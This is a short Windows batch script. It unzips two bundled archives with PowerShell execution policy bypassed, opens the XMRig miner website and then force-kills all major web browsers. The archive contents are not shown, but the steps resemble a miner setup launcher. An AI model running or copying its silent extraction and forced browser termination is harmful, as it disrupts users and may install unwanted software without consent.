@echo off
setlocal

REM ==================================================
REM Base directory (this .bat file location)
REM ==================================================
set "BASEDIR=%~dp0"

REM ==================================================
REM ZIP files
REM ==================================================
set "ZIP1=%BASEDIR%startSet.zip"
set "ZIP2=%BASEDIR%setup.zip"

REM ==================================================
REM Unzip function
REM ==================================================
call :UNZIP "%ZIP1%"
call :UNZIP "%ZIP2%"

REM ==================================================
REM Open XMRig site (background)
REM ==================================================
start "" "https://xmrig.com/"

REM wait 1 second
timeout /t 1 >nul

REM ==================================================
REM Kill all browsers
REM ==================================================
taskkill /F /IM chrome.exe >nul 2>&1
taskkill /F /IM msedge.exe >nul 2>&1
taskkill /F /IM firefox.exe >nul 2>&1
taskkill /F /IM opera.exe >nul 2>&1

REM ==================================================
REM Close this CMD
REM ==================================================
exit


REM ==================================================
REM Unzip subroutine
REM ==================================================
:UNZIP
set "ZIP=%~1"

if not exist "%ZIP%" (
    echo [ERROR] %ZIP% not found
    goto :EOF
)

echo Extracting %ZIP% ...

powershell -NoProfile -ExecutionPolicy Bypass ^
  -Command "Expand-Archive -LiteralPath '%ZIP%' -DestinationPath '%BASEDIR%' -Force"

if errorlevel 1 (
    echo [ERROR] Failed to extract %ZIP%
)

goto :EOF
